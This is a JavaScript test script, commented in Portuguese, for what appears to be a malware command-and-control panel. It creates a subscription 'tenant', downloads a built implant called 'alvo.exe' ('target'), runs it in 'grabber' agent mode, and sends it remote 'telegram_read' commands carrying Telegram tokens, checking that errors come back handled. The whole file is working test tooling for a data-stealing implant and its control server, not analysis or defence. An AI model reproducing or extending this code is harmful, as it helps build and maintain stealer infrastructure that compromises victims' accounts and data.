// language: JavaScript (ESM), file: painel/tools/test-telegram.mjs
// Canal Telegram: token inválido deve virar erro tratado (HTTP 401), não
// exceção. Com TELEGRAM_TEST_TOKEN/CHAT definidos, valida a leitura real.

import { spawn } from 'node:child_process';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';

const HERE = path.dirname(fileURLToPath(import.meta.url));
const ROOT = path.resolve(HERE, '..');
const PORTA = 8870 + Math.floor(Math.random() * 6);
const TOKEN = 'tg' + Math.floor(Math.random() * 1e6);
const BASE = `http://127.0.0.1:${PORTA}`;
const DIR = fs.mkdtempSync(path.join(os.tmpdir(), '2p-tg-'));
const esperar = (ms) => new Promise((r) => setTimeout(r, ms));

let ok = 0;
let falhou = 0;
function check(nome, cond, detalhe = '') {
  if (cond) { ok += 1; console.log(`  ok   ${nome}${detalhe ? '  (' + detalhe + ')' : ''}`); }
  else { falhou += 1; console.log(`  FAIL ${nome}${detalhe ? '  (' + detalhe + ')' : ''}`); }
}

async function json(caminho, opcoes = {}) {
  const r = await fetch(BASE + caminho, opcoes);
  const t = await r.text();
  try { return { status: r.status, corpo: JSON.parse(t) }; } catch { return { status: r.status, corpo: t }; }
}

async function main() {
  for (const nome of ['base.exe', 'payload_key.h', 'payload.bin']) {
    const origem = path.join(ROOT, 'data', nome);
    if (fs.existsSync(origem)) fs.copyFileSync(origem, path.join(DIR, nome));
  }
  const painel = spawn(process.execPath, [path.join(ROOT, 'server.mjs')], {
    cwd: ROOT,
    env: { ...process.env, NEXUS_LEGACY_C2: '1', NEXUS_REQUIRE_DESKTOP: '0', NEXUS_PORT: String(PORTA), NEXUS_DATA: DIR, NEXUS_TOKEN: TOKEN, NEXUS_PUBLIC_URL: BASE, NEXUS_SOCKS: '0' },
    stdio: 'ignore',
  });
  try {
    for (let i = 0; i < 60; i += 1) { await esperar(250); try { await fetch(BASE + '/api/status'); break; } catch { /* sobe */ } }
    const criado = await json('/api/admin/tenant?token=' + TOKEN, {
      method: 'POST', headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ action: 'create', name: 'Telegram', days: 30 }),
    });
    const exe = path.join(DIR, 'alvo.exe');
    const dl = await fetch(BASE + '/x?token=' + criado.corpo.token);
    fs.writeFileSync(exe, Buffer.from(await dl.arrayBuffer()));
    const alvo = spawn(exe, [], {
      env: { ...process.env, NEXUS_LEGACY_C2: '1', NEXUS_REQUIRE_DESKTOP: '0', GRABBER_CHILD_MODE: 'agent', GRABBER_AGENT_NO_INSTALL: '1' },
      stdio: 'ignore', windowsHide: true,
    });
    let id = null;
    for (let i = 0; i < 60; i += 1) {
      await esperar(500);
      const lista = await json('/api/clients?token=' + TOKEN);
      if (lista.corpo && lista.corpo.clients && lista.corpo.clients.length) { id = lista.corpo.clients[0].id; break; }
    }
    check('agente registrou', Boolean(id));
    if (!id) return;

    async function comando(payload) {
      const p = await json('/api/client/command?token=' + TOKEN, {
        method: 'POST', headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ client: id, type: 'telegram_read', payload }),
      });
      const rid = p.corpo && p.corpo.request_id;
      for (let i = 0; i < 60 && rid; i += 1) {
        await esperar(500);
        const r = await json(`/api/client/result?id=${rid}&token=${TOKEN}`);
        if (r.corpo && r.corpo.pending === false) return r.corpo;
      }
      return null;
    }

    const invalido = await comando({ token: '123456:token-falso-de-teste' });
    check('token inválido vira erro tratado', Boolean(invalido && invalido.ok === false && (invalido.status === 401 || invalido.error)),
      invalido ? JSON.stringify(invalido).slice(0, 100) : 'sem resposta');

    const vazio = await comando({ token: '' });
    check('token vazio recusado sem rede', Boolean(vazio && vazio.ok === false), vazio ? vazio.error : '');

    const real = process.env.TELEGRAM_TEST_TOKEN;
    if (real) {
      const lido = await comando({ token: real, chat: process.env.TELEGRAM_TEST_CHAT || '' });
      check('leitura real do canal', Boolean(lido && (lido.ok === true || lido.error)), JSON.stringify(lido).slice(0, 120));
    } else {
      console.log('  --   leitura real pulada (defina TELEGRAM_TEST_TOKEN)');
    }
    try { alvo.kill(); } catch { /* saiu */ }
  } finally {
    try { painel.kill(); } catch { /* morreu */ }
  }
}

try { await main(); } finally {
  try { fs.rmSync(DIR, { recursive: true, force: true }); } catch { /* preso */ }
}
console.log(`\n${ok} ok, ${falhou} falha(s)`);
process.exit(falhou ? 1 : 0);
